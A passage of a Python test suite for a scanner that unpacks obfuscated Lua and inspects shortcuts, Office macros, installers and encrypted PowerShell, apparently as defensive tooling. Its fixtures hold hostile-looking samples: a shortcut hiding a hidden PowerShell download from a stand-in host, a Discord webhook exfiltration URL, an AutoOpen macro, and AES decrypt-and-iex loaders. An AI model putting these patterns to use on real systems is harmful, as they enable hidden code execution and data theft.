    def test_the_hidden_text_is_judged(self):
        found = scan.scan(self.lines(lambda d: bytes(c ^ 200 for c in d)).encode())
        self.assertEqual(found.level, scan.HIGH)

    def test_normal_scripts_are_left_alone(self):
        source = b"""local a, b = "Hello", "World" f("text", 5) g("Slow motion", "Double tap") x = {1,2,3,4,5}
            y = {255,200,10,30} z = {17,33,49,65,81,97} h("\\x48\\x8B\\xCC\\xCC\\x0F") c = {[1]="\\a", [2]="\\b"}"""
        self.assertEqual(scramble.solve(source), ([], 0))
        self.assertEqual(scan.scan(source).protectors, [])

    def test_unknown_key_is_said(self):
        rand = random.Random(9)
        source = "\n".join(f"f({samples.escaped(bytes(rand.randrange(256) for _ in range(20)))})" for _ in range(30))
        self.assertEqual(scramble.solve(source.encode()), ([], 30))
        self.assertTrue(scan.scan(source.encode()).blind)

    def test_stays_fast(self):
        start = time.monotonic()
        for source in (b"a" * 300_000, b"a.b:" * 60_000, b'f("' * 60_000, b"{1," * 60_000, b"f({1,1,1,1," + b"1," * 60_000):
            scramble.solve(source)
        self.assertLess(time.monotonic() - start, 10)


class Prometheus(unittest.TestCase):
    TEXTS = Scramblers.TEXTS + ["readfile", "string", "char", "caf\u00e9", "\u043f\u0440\u0438\u0432\u0435\u0442 \u043c\u0438\u0440"]

    def test_every_layout(self):
        for encoding in ("mixed", "base64", "base85"):
            for encrypt, mixed_order in ((False, False), (True, False), (True, True)):
                for seed in range(3):
                    with self.subTest(encoding=encoding, encrypt=encrypt, mixed_order=mixed_order, seed=seed):
                        source = samples.prometheus(self.TEXTS, encoding, encrypt, mixed_order=mixed_order, seed=seed, plain=["valid"])
                        result, = unpack.unpack(source)
                        self.assertEqual(result.protector, "Prometheus")
                        self.assertEqual(set(result.texts), {*self.TEXTS, "valid"})
                        self.assertTrue(result.complete)

    def test_known_answer(self):
        # the example in the documentation of Prometheus 0.2.6
        source = rb"""local x, F do local K, J, j = 0, 2, {} local function B() if #j == 0 then
            K = (K * 173 + 8408159861491) % 35184372088832 repeat J = (J * 160) % 257 until J ~= 1 end end
            function F(x, k) K = k % 35184372088832 J = k % 255 + 2 local i = 198 end end
            print(x[F("\219\018Q%~Y\225\128u\128\208&\155", 6909832146399)])"""
        self.assertEqual(prometheus.texts(source), (["Hello, World!"], 0, 0, True))

    def test_very_short_texts_can_stay_unsure(self):
        result, = unpack.unpack(samples.prometheus([*self.TEXTS, "x", "ui"], mixed_order=True))
        self.assertLessEqual(set(result.texts) - {"x", "ui"}, set(self.TEXTS))
        self.assertTrue(result.mostly)
        self.assertFalse(result.complete)

    def test_the_text_is_judged(self):
        for mixed_order in (False, True):
            found = scan.scan(samples.prometheus(self.TEXTS, mixed_order=mixed_order))
            self.assertIn((scan.HIGH, "can send data to a chat or upload site"),
                          scan.scan(samples.prometheus(["https://discord.com/api/webhooks/1/abc", *self.TEXTS])).hits)
            self.assertEqual((found.level, found.blind), (scan.HIGH, []))

    def test_changed_keys_are_not_called_checked(self):
        source = samples.prometheus(self.TEXTS, sums=False).replace(b"%(257)", b"%(257)", 1)
        root = source[source.index(b"t=t*(") + 5:].split(b")")[0]
        found = scan.scan(source.replace(b"t=t*(" + root, b"t=t*(1" + root))
        self.assertTrue(found.blind)

    def test_newest_version_with_tables_taken_apart(self):
        table = ",".join(f"[r{i}]=q{i}" for i in range(64))
        self.assertTrue(scan.scan(f"local function f() local t={{{table}}} end".encode()).blind)

    def test_normal_scripts_are_left_alone(self):
        letters = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
        table = ",".join(f'["{c}"]={i}' for i, c in enumerate(letters))
        for source in (f'local d={{{table}}} local names={{"Head","Body","Legs"}}',
                       'local max = 35184372088832 f("text", 257) g("other", 5000000)'):
            self.assertEqual([r.protector for r in unpack.unpack(source.encode())], [])

    def test_numbers_as_sums(self):
        for text, value in (("(3+4)*2-(-5)", 19), ("2^3^0", 2), ("-2^2", -4), ("1.5e3%0X10", 12), ("10-3-2", 5), ("2*3^2", 18)):
            self.assertEqual(prometheus._fold(prometheus._tokens(text.encode()))[0], ("n", value))
        for text in ("x*3+4", "x-3+4", "3+4*x"):
            self.assertEqual(len(prometheus._fold(prometheus._tokens(text.encode()))), 5)

    def test_damage_never_crashes(self):
        rand = random.Random(3)
        whole = samples.prometheus(self.TEXTS, mixed_order=True)
        for _ in range(60):
            data = bytearray(whole)
            for _ in range(rand.randrange(1, 6)):
                data[rand.randrange(len(data))] = rand.randrange(256)
            prometheus.texts(bytes(data))
            prometheus.texts(whole[:rand.randrange(len(whole))])

    def test_stays_fast(self):
        start = time.monotonic()
        mark = b" 35184372088832 257 "
        for part in (b"(", b"-", b"{", b"1+", b"((1)", b"{1,", b'{"', b"2^", b'["a"]=1,', b"[a]=b,", b"function(", b"1 3 "):
            prometheus.texts(part * (120_000 // len(part)) + mark)
        self.assertLess(time.monotonic() - start, 20)


class Carriers(unittest.TestCase):
    """Shortcuts, Java, Office files and installers."""

    def walk(self, name, data):
        with tempfile.TemporaryDirectory() as folder:
            path = os.path.join(folder, name)
            with open(path, "wb") as handle:
                handle.write(data)
            return list(files.walk(path))

    def verdicts(self, name, data):
        return {e.name: report.describe(e.name, e.data)[0] for e in self.walk(name, data) if not e.problem}

    @staticmethod
    def zipped(*items):
        out = io.BytesIO()
        with zipfile.ZipFile(out, "w") as archive:
            for name, data in items:
                archive.writestr(name, data)
        return out.getvalue()

    def test_shortcut(self):
        data = samples.shortcut("C:\\Windows\\System32\\cmd.exe", " " * 300 + "/c powershell -w hidden iwr http://x.test/a")
        text = "\n".join(report.describe("readme.txt.lnk", data)[2])
        self.assertIn("cmd.exe /c powershell -w hidden iwr", text)
        self.assertIn("hides a command", text)
        self.assertIn("longer than Windows shows", text)
        self.assertNotIn("Reason to look", "\n".join(report.describe("a.lnk", samples.shortcut("C:\\game.exe", "-x"))[2]))
        self.assertIn("damaged", "\n".join(report.describe("a.lnk", data[:90])[2]))

    def test_java(self):
        bad = samples.java_class(["https://discord.com/api/webhooks/1/x"], [("java/lang/Runtime", "exec")])
        good = samples.java_class(["hello", "localStorage"], [("java/lang/String", "length")])
        self.assertEqual(carriers.java_class(bad)[1], ["java/lang/Runtime.exec"])
        self.assertEqual(self.verdicts("mod.jar", self.zipped(("a/A.class", good), ("a/B.class", bad)))
                         ["mod.jar" + files.JAVA], report.READ)
        self.assertEqual(self.verdicts("mod.jar", self.zipped(("a/A.class", good)))["mod.jar" + files.JAVA], report.FINE)
        self.assertEqual(self.verdicts("A.class", bad)["A.class" + files.JAVA], report.READ)
        broken = [e.problem for e in self.walk("mod.jar", self.zipped(("a/A.class", bad[:60]))) if e.problem]
        self.assertIn("1 of 1 Java classes", broken[0])

    def test_macro_packing(self):
        # the worked example of Microsoft's own description of the format
        packed = bytes.fromhex("012fb00023616161626364658266007061676869 6a0138 0861 6b6c0030 6d6e6f70 0671 0270 0410"
                               "7273747576 1077 78797a00 3c".replace(" ", ""))
        self.assertEqual(carriers.vba(packed), b"#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa")

    def test_office_macros(self):
        source = b'e VB_Name = "M"\r\nSub AutoOpen()\r\nCreateObject("WScript.Shell").Run "powershell"\r\nEnd Sub\r\n'
        old = samples.ole([("Module1", samples.macro(source)), ("_VBA_PROJECT", b"x"), ("WordDocument", bytes(5000))])
        self.assertEqual(files.kind(old), "OFFICE FILE")
        for name, data in (("a.doc", old), ("a.docm", self.zipped(("word/vbaProject.bin", old)))):
            found = self.verdicts(name, data)
            self.assertEqual([v for n, v in found.items() if n.endswith(".vba")], [report.READ])
        self.assertEqual(self.verdicts("b.doc", samples.ole([("WordDocument", bytes(5000))])), {"b.doc": report.FINE})
        for streams, word in (([("_VBA_PROJECT", b"x")], "macros"), ([("EncryptedPackage", b"x")], "password"),
                              ([("Workbook", struct.pack("<HH", 0x85, 8) + bytes(5) + b"\1\0\0")], "Excel 4")):
            self.assertTrue(any(word in (e.problem or "") for e in self.walk("c.xls", samples.ole(streams))), word)

    def test_file_in_document(self):
        content = b"os.execute('x')"
        part = bytes(6) + b"a.lua\0C:\\a.lua\0" + bytes(4) + struct.pack("<I", 2) + b"t\0" + struct.pack("<I", len(content)) + content
        found = self.verdicts("a.doc", samples.ole([("\1Ole10Native", part)]))
        self.assertEqual(found["a.doc >> a.lua"], report.READ)

    def test_document_that_loads_a_template(self):
        link = '<Relationship Id="1" Type="http://x.test/%s" Target="http://x.test/a.dotm" TargetMode="External"/>'
        for sort, result in (("attachedTemplate", report.READ), ("hyperlink", report.FINE)):
            found = self.verdicts("a.docx", self.zipped(("word/_rels/settings.xml.rels", link % sort)))
            self.assertEqual(found["a.docx >> word/_rels/settings.xml.rels"], result)

    def test_msi(self):
        data = samples.msi([(50, "cmd.exe", "/c start x"), (38, "", 'CreateObject("WScript.Shell").Run "powershell"'),
                            (6, "run", "")], [("Binary.run", b"os.execute()"), ("Binary.lib", samples.dll({"a.dll": ["x"]}))])
        self.assertEqual(files.kind(data), "MSI INSTALLER")
        found = self.verdicts("a.msi", data)
        self.assertEqual(found["a.msi >> step 2.vbs"], report.READ)
        self.assertIn("a.msi >> Binary.run.vbs", found)
        self.assertEqual(found["a.msi >> Binary.lib"], report.PROGRAM)
        self.assertIn("cmd.exe /c start x", "\n".join(report.describe("a.msi", data)[2]))

    def test_nsis(self):
        inner = [("one.lua", b"os.execute('x')"), ("two.lua", b"print(1)"), ("lib.dll", samples.dll({"a.dll": ["x"]}))]
        for solid in (True, False):
            data = samples.nsis(inner, ["schtasks /create /tn x"], solid)
            found = self.verdicts("setup.exe", data)
            self.assertEqual(found, {"setup.exe": report.PROGRAM, "setup.exe >> one.lua": report.READ,
                                     "setup.exe >> two.lua": report.FINE, "setup.exe >> lib.dll": report.PROGRAM})
            self.assertIn("schtasks", "\n".join(report.describe("setup.exe", data)[2]))
            broken = self.walk("setup.exe", data[:data.index(b"NullsoftInst") + 40])
            self.assertTrue(any("NOT CHECKED" in (e.problem or "") for e in broken))

    def test_cab(self):
        inner = [("a.lua", b"os.execute('x')" * 4000), ("b.lua", b"print(1)")]
        data = samples.cab(inner)
        self.assertEqual(carriers.cab(data, 10**6), inner)
        self.assertEqual(self.verdicts("a.cab", data)["a.cab >> a.lua"], report.READ)
        # in the middle of a program
        self.assertIn("a.exe >> archive in it >> a.lua", self.verdicts("a.exe", samples.dll({"a.dll": ["x"]}, data)))

    def test_what_cannot_be_opened_is_said(self):
        program = samples.dll({"a.dll": ["x"]})
        for extra, word in ((b"Inno Setup Setup Data (6.2.2)", "Inno Setup 6.2.2"), (b"AU3!EA06", "AutoIt")):
            self.assertTrue(any(word in (e.problem or "") for e in self.walk("a.exe", program + extra)), word)

    def test_protection(self):
        plain = samples.dll({"a.dll": ["x"]})
        self.assertEqual(pe.PE(plain).protection(), [])
        for section, name in ((b".vmp0\0\0\0", "VMProtect"), (b".themida", "Themida"), (b"UPX0\0\0\0\0", "UPX")):
            data = plain.replace(b".rdata\0\0", section)
            self.assertIn(name, pe.PE(data).protection()[0])
            self.assertIn(name, "\n".join(report.describe("a.dll", data)[2]))

    def test_names_of_protectors(self):
        packed = b"return(function(...)local a='" + b"\\065" * 900 + b"' end)(...)"
        for start, name in ((b"--[[ v1.0.0 https://wearedevs.net/obfuscator ]] ", "WeAreDevs"), (b"-- AztupBrew V2 ", "AztupBrew"),
                            (b"--[[ Obfuscated with SomethingNew 3.1 ]]", "SomethingNew 3.1")):
            result = scan.scan(start + b"\n" + packed)
            self.assertIn(name, [r.protector for r in result.protectors])
            self.assertTrue(result.blind)
        self.assertFalse(scan.scan(b"-- works with moonsec and luraph\nprint(1)\n").blind)

    def test_damage_never_crashes(self):
        random.seed(4)
        good = [samples.shortcut("C:\\a.exe", "x"), samples.java_class(["a"], [("b", "c")]), samples.nsis([("a.lua", b"x")], ["b"]),
                samples.msi([(50, "a", "b")]), samples.ole([("M", samples.macro(b"e x"))]), samples.cab([("a", b"b" * 99)])]
        for source in good:
            for _ in range(60):
                broken = bytearray(source)
                for _ in range(4):
                    broken[random.randrange(len(broken))] = random.randrange(256)
                self.verdicts("x.bin", bytes(broken[:random.randrange(20, len(broken) + 1)]))


class CommandLine(unittest.TestCase):
    def run_cli(self, *args):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = cli.main(list(args))
        return code, out.getvalue(), err.getvalue()

    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.folder = folder.name
        self.write("bad.lua", b"-- line one\nos.execute('x')\n")
        self.write("good.lua", b"print(1)\n")
        self.write("packed.lua", samples.ironbrew2(TEXTS * 5))
        self.write("fake.lua", samples.dll({"KERNEL32.dll": ["WinExec"]}))

    def write(self, name, data):
        with open(os.path.join(self.folder, name), "wb") as handle:
            handle.write(data)

    def test_list(self):
        code, out, _ = self.run_cli("list", self.folder)
        self.assertEqual(code, 0)
        self.assertRegex(out, r"WINDOWS PROGRAM\s+fake\.lua\s+<-- look at this")

    def test_watch(self):
        folder = os.path.join(self.folder, "in")
        os.mkdir(folder)
        self.write(os.path.join("in", "old.lua"), b"os.execute('x')")
        watcher = watch.Watcher(folder)
        self.write(os.path.join("in", "new.lua"), b"os.execute('x')")
        self.write(os.path.join("in", "half.lua.crdownload"), b"x")
        self.assertEqual(watcher.look(), [])  # it can still be growing
        self.assertEqual([os.path.basename(path) for path in watcher.look()], ["new.lua"])
        os.replace(os.path.join(folder, "half.lua.crdownload"), os.path.join(folder, "done.lua"))
        os.remove(os.path.join(folder, "new.lua"))
        self.assertEqual([len(watcher.look()) for _ in range(3)], [0, 1, 0])

        rounds = iter([lambda: self.write(os.path.join("in", "bad.lua"), b"os.execute('x')"), lambda: self.write(os.path.join("in", "fine.lua"), b"print(5)")])
        with mock.patch("time.sleep", lambda seconds: next(rounds, lambda: None)()):
            code, out, _ = self.run_cli("watch", folder, "--looks", "4")
        self.assertEqual(code, 0)
        self.assertIn("LOOK AT THIS: bad.lua\n    READ IT FIRST\n        - starts programs (os.execute)", out)
        self.assertIn("fine.lua: Nothing bad found", out)
        self.assertNotIn("old.lua", out)
        self.assertEqual(self.run_cli("watch", os.path.join(folder, "missing"))[0], 2)

    def test_compare(self):
        def folder(name, content):
            os.mkdir(os.path.join(self.folder, name))
            for file, data in content.items():
                self.write(os.path.join(name, file), data)
            return os.path.join(self.folder, name)

        old = folder("v1", {"a.lua": b"print(1)", "same.lua": b"print(2)", "b.lua": b"print(3)", "gone.lua": b"print(4)"})
        new = folder("v2", {"a.lua": b"print(1) os.execute('x') get('https://a.example/x')", "same.lua": b"print(2)", "c.lua": b"print(3)", "n.ps1": b"iex x"})
        code, out, _ = self.run_cli("compare", old, new)
        self.assertEqual(code, 1)
        self.assertIn("CHANGED: a.lua\n    result: Nothing bad found -> READ IT FIRST\n    + starts programs: os.execute\n", out)
        self.assertIn("+ web addresses: https://a.example/x", out)
        self.assertEqual(out.count("os.execute"), 1)
        self.assertIn("NEW FILE: n.ps1", out)
        self.assertIn("GONE:\n    gone.lua", out)
        self.assertIn("1 changed, 1 new, 1 gone, 2 the same", out)
        code, out, _ = self.run_cli("compare", os.path.join(new, "a.lua"), os.path.join(old, "b.lua"))  # two files, other names
        self.assertEqual(code, 0)
        self.assertIn("- starts programs: os.execute", out)
        self.assertEqual(self.run_cli("compare", old, os.path.join(self.folder, "missing"))[0], 2)

    def test_dropped_files(self):
        answers = iter(["r", ""])
        out, target = io.StringIO(), os.path.join(self.folder, "reports")
        paths = [os.path.join(self.folder, "bad.lua"), os.path.join(self.folder, "good.lua")]
        with contextlib.redirect_stdout(out):
            code = cli.dropped(paths, target, lambda text: next(answers))
        self.assertEqual(code, 1)
        self.assertIn("READ IT FIRST: bad.lua", out.getvalue())
        self.assertEqual(sorted(os.listdir(target)), ["bad.lua-1.md", "good.lua-1.md"])
        answers = iter([f'"{paths[1]}"', ""])  # started without a file: a path can be pasted
        with contextlib.redirect_stdout(out):
            self.assertEqual(cli.dropped([], target, lambda text: next(answers)), 0)

    def test_scan(self):
        code, out, _ = self.run_cli("scan", self.folder)
        self.assertEqual(code, 1)
        self.assertIn("[HIGH] bad.lua", out)
        self.assertIn("[HIGH] fake.lua", out)
        self.assertNotIn("good.lua", out)

    def test_show(self):
        _, out, _ = self.run_cli("show", self.folder, r"os\.execute")
        self.assertIn("bad.lua:2", out)

    def test_report_never_overwrites(self):
        target = os.path.join(self.folder, "report.md")
        self.assertEqual(self.run_cli("report", self.folder, "-o", target)[0], 0)
        with open(target, encoding="utf-8") as handle:
            text = handle.read()
        self.assertIn("| `bad.lua` | READ IT FIRST |", text)
        self.assertIn("| `fake.lua` | PROGRAM, not a script |", text)
        self.assertIn("- **Starts programs:** `WinExec`", text)
        self.assertEqual(self.run_cli("report", self.folder, "-o", target)[0], 2)

    def test_check(self):
        self.write("note.lua", b'http.get("https://pastebin.com/raw/abc")')
        for args in (("check", self.folder), (self.folder,), (self.folder, "--jobs", "2")):
            code, out, _ = self.run_cli(*args)
            self.assertEqual(code, 1)
            self.assertIn("READ IT FIRST: bad.lua", out)
            self.assertIn("read the note: note.lua", out)
            self.assertIn("PROGRAM, not a script: fake.lua", out)
            self.assertNotIn("good.lua", out)
        self.assertIn("good.lua", self.run_cli("check", self.folder, "--all")[1])
        self.assertEqual(self.run_cli("check", os.path.join(self.folder, "good.lua"))[0], 0)

    def test_exit_codes(self):
        """What could not be checked must not end like a good file."""
        def folder(name, **content):
            os.mkdir(os.path.join(self.folder, name))
            for file, data in content.items():
                self.write(os.path.join(name, file.replace("_", ".")), data)
            return os.path.join(self.folder, name)

        good, bad = folder("good", a_lua=b"print(1)"), folder("bad", a_lua=b"os.execute('x')")
        closed = folder("closed", a_lua=b"print(1)", b_lua=bytes(range(256)) * 9)
        noise = folder("noise", a_lua=b"print(1)", b_lua=bytes(range(1, 256)) * 9)  # unknown data without a zero byte
        packed = folder("packed", a_js=b"var a=1;" + b"".join(b"_0x%04x(_0xabcd(%d));" % (i, i) for i in range(40)))
        empty, other = folder("empty"), folder("other", a_png=b"\x89PNG\r\n\x1a\n" + bytes(50))
        for code, paths in ((0, [good]), (1, [bad]), (3, [closed]), (3, [noise]), (3, [packed]), (3, [empty]), (3, [other]),
                            (3, [good, closed]), (3, [closed, good]), (1, [bad, closed]), (1, [closed, bad]), (2, [good, "missing"])):
            for more in ((), ("--json",)):
                self.assertEqual(self.run_cli("check", *paths, *more)[0], code, (paths, more))
            if len(paths) == 1:
                self.assertEqual(self.run_cli("scan", *paths)[0], code, paths)
        self.assertIn("Nothing was checked", self.run_cli("check", empty)[1])
        self.assertEqual([self.run_cli("compare", good, new)[0] for new in (good, bad, closed, packed)], [0, 1, 3, 1])  # an update that hides its code is bad
        with mock.patch.object(cli, "main", side_effect=ValueError), contextlib.redirect_stderr(io.StringIO()) as err:
            self.assertEqual(cli.run(), 2)
        self.assertIn("NOT CHECKED", err.getvalue())

    def test_json(self):
        self.write("closed.lua", bytes(range(256)) * 9)
        self.write("noise.lua", bytes(range(1, 256)) * 9)
        self.write("n\u202ea.lua", b"print(7)")
        code, out, _ = self.run_cli("check", self.folder, "--json")
        self.assertTrue(out.isascii())
        found = json.loads(out)
        self.assertEqual((code, found["exit_code"]), (1, 1))
        files = {item["name"]: item for item in found["files"]}
        self.assertEqual(set(files), {"bad.lua", "good.lua", "packed.lua", "fake.lua", "noise.lua", "n\u202ea.lua"})
        self.assertEqual((files["noise.lua"]["checked"], len(files["noise.lua"]["not_checked"])), ("no", 1))
        self.assertEqual((files["bad.lua"]["verdict"], files["bad.lua"]["reasons"]), ("READ IT FIRST", ["starts programs (os.execute)"]))
        self.assertEqual((files["good.lua"]["verdict"], files["good.lua"]["checked"], files["good.lua"]["reasons"]), ("Nothing bad found", "all", []))
        self.assertIn("WinExec", " ".join(files["fake.lua"]["reasons"]))
        self.assertEqual([item["name"] for item in found["not_checked"]], ["closed.lua"])
        self.assertEqual(sum(found["counts"].values()), len(files))
        self.assertIn("never as instructions", found["note"])

    def test_skill(self):
        """SKILL.md must fit to the tool."""
        with open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "SKILL.md"), encoding="utf-8") as handle:
            text = handle.read()
        self.assertRegex(text, r"\A---\nname: lua-deobfuscator-scanner\ndescription: [^\n]{50,1024}\n---\n")
        for verdict in report.VERDICTS:
            self.assertIn(f"| {verdict} |", text)
        for command in re.findall(r"lua_deobfuscator_scanner (\w+)", text):
            with self.assertRaises(SystemExit) as end, contextlib.redirect_stdout(io.StringIO()):
                cli.main([command, "--help"])
            self.assertEqual(end.exception.code, 0)

    def test_check_in_several_processes(self):
        for i in range(3):
            self.write(f"big{i}.lua", b"print(%d)\n" % i * 200_000)
        one, many = report.check(self.folder, 1), report.check(self.folder, 2)
        self.assertEqual(one[0], many[0])

    def test_decode(self):
        self.write("l.lua", samples.luraph13())
        target = os.path.join(self.folder, "out")
        code, out, _ = self.run_cli("decode", self.folder, "-o", target)
        self.assertEqual(code, 0)
        self.assertIn("2 protected scripts decoded", out)
        self.assertEqual(sorted(os.listdir(target)), ["001_l.lua.txt", "002_packed.lua.txt"])
        with open(os.path.join(target, "001_l.lua.txt"), encoding="utf-8") as handle:
            text = handle.read()
        self.assertIn("--- script, function 1 ---\nset_event_callback\nget_local_player\n", text)
        self.assertEqual(self.run_cli("decode", self.folder, "-o", target)[0], 2)

    def test_unpack_never_overwrites(self):
        target = os.path.join(self.folder, "out")
        packed = os.path.join(self.folder, "packed.lua")
        self.assertEqual(self.run_cli("unpack", packed, "-o", target)[0], 0)
        self.assertEqual(sorted(os.listdir(target)), ["00.bin", "00.texts.txt"])
        self.assertEqual(self.run_cli("unpack", packed, "-o", target)[0], 2)

    def test_pe(self):
        code, out, _ = self.run_cli("pe", os.path.join(self.folder, "fake.lua"))
        self.assertEqual(code, 0)
        self.assertIn("starts programs: WinExec", out)

    def test_missing_folder(self):
        missing, target = os.path.join(self.folder, "nope"), os.path.join(self.folder, "r.md")
        for args in (("list", missing), ("scan", missing), ("show", missing, "x"), ("report", missing, "-o", target)):
            code, _, err = self.run_cli(*args)
            self.assertEqual(code, 2, args)
            self.assertIn("not found", err)
        self.assertFalse(os.path.exists(target))

    def test_folder_that_cannot_be_opened(self):
        def closed(path, onerror):
            onerror(PermissionError(13, "Permission denied", os.path.join(path, "locked")))
            return []

        with mock.patch("os.walk", closed):
            _, out, _ = self.run_cli("scan", self.folder)
        self.assertIn("[NOT CHECKED] locked: cannot open folder", out)

    def test_missing_file(self):
        self.assertEqual(self.run_cli("pe", os.path.join(self.folder, "nope"))[0], 2)


class Ciphers(unittest.TestCase):
    """The values were made by Windows with made-up keys, or stand in the official descriptions."""
    PLAIN = b'Write-Output "a harmless example"; ' * 3
    MADE = (
        ("aes", "cbc", "pkcs7", "m4WfXpGWmfGa8PUS2J88OQ0+vxpPWbosKNP/HxtIMkQ=", "2Bb0jOr7/dgCIxnbtAcc0g==",
         "EMbu9GfvM9YfF9fTpcU7ZmN8Ct3Q3QnRObe8L3FtrEoxqGG9IoK0MCnSeQZWElkkASdzvZ77Aq2xrGwfMcXjmDbPwv3v00NyumJ5zfA1v+xnEE/XhKpcTLpSBDVr3ll12zYoUV7dY79N/aylUGPkTg=="),
        ("des", "cbc", "pkcs7", "+OsCtRHAwTDzkRjeClXo6XixJhYcZs6j", "Ndp10oQniYE=",
         "MtQ1tXwVVKYCb94FhWpVMszhxxCNRW6I85QeWaZXgaKrEs7DR5up1/EbC6KI+KHp6kLifRnD3XQIEE0Uyd5TBmPYGCty3j2Zs2uDAPfOcRhjt95RPAgixTJk6ymyuhCGOopsweZatanv+qeo6mNicA=="),
        ("des", "ecb", "ansix923", "toiEwHkpcOY=", "5I7pou+StHw=",
         "ddjxDb4glsu5eTpG7pe8fYWIpDfSen58Pt5l6+u74fW8u0i9OMLgoRKHFsIeiiMDCPGopixvATlRdBwUY90P3566w1oqqC2fTUmn0ADrlcVbAmAikNmcB4C2692EVlb2Vb0N9BY5te6NQW+bdNY1ZQ=="),
    )
    SECURE = (
        "76492d1116743f0423413b16050a5345MgB8AHcARQBwAEwAKwBKAEwANAA3AGQAcABMAEkAUQBWAHEAcABsACsAWABzAEEAPQA9AHwANgA0ADcAMwA5AGMAZABlAGQAMAAyADUAOQBm"
        "ADcANgA1ADgAMQAwAGQANQA2AGEAMwA4AGYAZAA2ADEAZQA3AGYANAAzAGMAYgAzADEAYwAzAGQAYwAyADAAYwBmADcAOABhADMAYwBiADcANgAwADEAOAA2AGYAZABkADMAZgAyADAA"
        "MgA4ADMAMwA5AGIAYgA4ADkANwAwAGQANgA5ADYANwA1ADEAMAA3ADMAYwBlADQAYwA0ADMANgBhAGMAOAA0ADgAZgBiAGIAZQAwADQAYQBmADAAOABjADEAYQA0AGMAZQAzADIAMwBj"
        "ADgAZgA2ADUAYwAyADcANgA5AGMAZQBmAGQAYwA2AGQAMAA1ADcAZAA1ADIANQAwADIAOQAzADkAZAAxAGQANgA3ADIAOABjADEAZQA1ADEAMQA=")

    def test_windows(self):
        for sort, mode, padding, key, iv, data in self.MADE:
            key, iv, data = map(base64.b64decode, (key, iv, data))
            with self.subTest(sort=sort, mode=mode):
                self.assertEqual(ciphers.decrypt(sort, mode, key, iv, data, padding), self.PLAIN)
                with self.assertRaises(ciphers.Wrong):
                    ciphers.decrypt(sort, mode, key[1:], iv, data, padding)
                with self.assertRaises(ciphers.Wrong):
                    ciphers.decrypt(sort, mode, key, iv, data[1:], padding)

    def test_official(self):
        text = "6bc1bee22e409f96e93d7e117393172aae2d8a571e03ac9c9eb76fac45af8e51"
        for mode, key, iv, data, plain in (
                ("ctr", "2b7e151628aed2a6abf7158809cf4f3c", "f0f1f2f3f4f5f6f7f8f9fafbfcfdfeff",
                 "874d6191b620e3261bef6864990db6ce9806f66b7970fdff8617187bb9fffdff", text),
                ("gcm", "feffe9928665731c6d6a8f9467308308", "cafebabefacedbaddecaf888",
                 "42831ec2217774244b7221b784d0d49ce3aa212f2c02a4e035c17e2329aca12e",
                 "d9313225f88406e5a55909c5aff5269a86a7a9531534f7da2e4c303d8a318a72")):
            self.assertEqual(ciphers.decrypt("aes", mode, *map(bytes.fromhex, (key, iv, data))).hex(), plain)
        self.assertEqual(ciphers.fernet(b"cw_0x689RpI-jtRR7oE8h_eQsKImvJapLeSbXpwF4e4=", b"gAAAAAAdwJ6wAAECAwQFBgcICQoLDA0ODy021cpGVWKZ_eEwCGM4BLLF_5CV9dOPmrhuVUPgJobwOz7JcbmrR64jVmpU4IwqDA=="), b"hello")

    def test_secure_string(self):
        self.assertEqual(ciphers.secure_string(self.SECURE, bytes(range(1, 17))), 'Write-Output "from a secure string"')
        for text in ("", "abc", self.SECURE[:90]):
            with self.assertRaises(ciphers.Wrong):
                ciphers.secure_string(text, bytes(range(1, 17)))


class Encrypted(unittest.TestCase):
    """Scripts that carry their key along."""
    COMMAND = b"Start-Process calc; $a = 'made up'"
    KEYS = f"$k=[Convert]::FromBase64String('{samples.text64(samples.KEY)}');$v=[Convert]::FromBase64String('{samples.text64(samples.IV)}');"
    PROGRAM = samples.dotnet([("System.Diagnostics", "Process", "Start")], ["a made-up text in it"])

    def found(self, name, source, text, rule="hides commands with encryption"):
        result = scan.scan(source.encode(), name)
        self.assertIn(text, result.text)
        self.assertIn((scan.HIGH, rule), result.hits)
        return result

    def test_powershell(self):
        data = samples.text64(samples.locked(self.COMMAND))
        packed = samples.text64(samples.locked(gzip.compress(self.COMMAND)))
        slow = hashlib.pbkdf2_hmac("sha1", b"made up", bytes(range(1, 9)), 1000, 48)
        hashed = hashlib.sha256(b"made up").digest()
        for source, rule in (
                (f"$a=[Security.Cryptography.Aes]::Create();$a.Key=$k;$a.IV=$v;$x=[Convert]::FromBase64String('{data}');"
                 "iex ([Text.Encoding]::UTF8.GetString($a.CreateDecryptor().TransformFinalBlock($x,0,$x.Length)))", None),
                (f"$a=New-Object Security.Cryptography.AesManaged\n$m=New-Object IO.MemoryStream(,[Convert]::FromBase64String('{packed}'))\n"
                 "$c=New-Object Security.Cryptography.CryptoStream($m,$a.CreateDecryptor($k,$v),[Security.Cryptography.CryptoStreamMode]::Read)\n"
                 "$g=New-Object IO.Compression.GzipStream($c,[IO.Compression.CompressionMode]::Decompress)\n"
                 "iex (New-Object IO.StreamReader($g)).ReadToEnd()", "runs text as code"),
                ("function D($t){$p=New-Object Security.Cryptography.Rfc2898DeriveBytes('made up',[byte[]](1..8),1000);"
                 "$a=New-Object Security.Cryptography.RijndaelManaged;$a.Key=$p.GetBytes(32);$a.IV=$p.GetBytes(16);"
                 "$b=[Convert]::FromBase64String($t);$m=New-Object IO.MemoryStream;"
                 "$c=New-Object Security.Cryptography.CryptoStream($m,$a.CreateDecryptor(),'Write');$c.Write($b,0,$b.Length);$c.Close();"
                 f"[Text.Encoding]::UTF8.GetString($m.ToArray())}}iex (D '{samples.text64(samples.locked(self.COMMAND, slow[:32], slow[32:]))}')", None),
                ("$h=[Security.Cryptography.SHA256]::Create().ComputeHash([Text.Encoding]::UTF8.GetBytes('made up'));"
                 f"$a=[Security.Cryptography.SymmetricAlgorithm]::Create('AES');$x=[Convert]::FromBase64String('{samples.text64(samples.locked(self.COMMAND, hashed))}');"
                 "iex ([Text.Encoding]::UTF8.GetString($a.CreateDecryptor($h,$v).TransformFinalBlock($x,0,$x.Length)))", None)):
            with self.subTest(source=source[:60]):
                self.found("a.ps1", self.KEYS + source, "Start-Process calc; $a = 'made up'", rule or "hides commands with encryption")

    def test_secure_string(self):
